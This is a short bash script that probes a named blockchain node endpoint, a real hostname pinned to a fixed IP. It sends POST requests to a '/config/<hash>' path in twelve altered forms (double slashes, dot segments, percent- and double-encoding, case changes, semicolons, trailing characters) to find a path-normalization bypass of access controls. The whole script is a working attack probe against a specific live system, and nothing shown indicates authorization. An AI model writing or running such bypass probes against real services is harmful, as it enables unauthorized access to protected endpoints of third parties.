#!/bin/bash
H=chromia-mainnet-system.dwellir.com
I=185.176.96.154
R=7E5BE539EF62E48DDA7035867E67734A70833A69D2F162C457282C319AA58AE4
try(){ echo "=== $1"; curl -s --path-as-is -o /tmp/c -w "%{http_code} %{size_download}\n" -m 8 --noproxy '*' --resolve $H:443:$I -X POST -H 'Content-Type: text/xml' --data-binary 'hello' "https://$H$2"; head -c 100 /tmp/c; echo; }
try "double slash" "//config/$R"
try "dot" "/./config/$R"
try "upper" "/CONFIG/$R"
try "enc-c" "/%63onfig/$R"
try "slash-enc" "/config%2F$R"
try "semi" "/config;/$R"
try "trailing-dot" "/config/$R."
try "dup-slash" "/config//$R"
try "dotdot" "/config/../config/$R"
try "query" "/config/$R?x=1"
try "enc-slash2" "/config%252F$R"
try "space" "/config /$R"
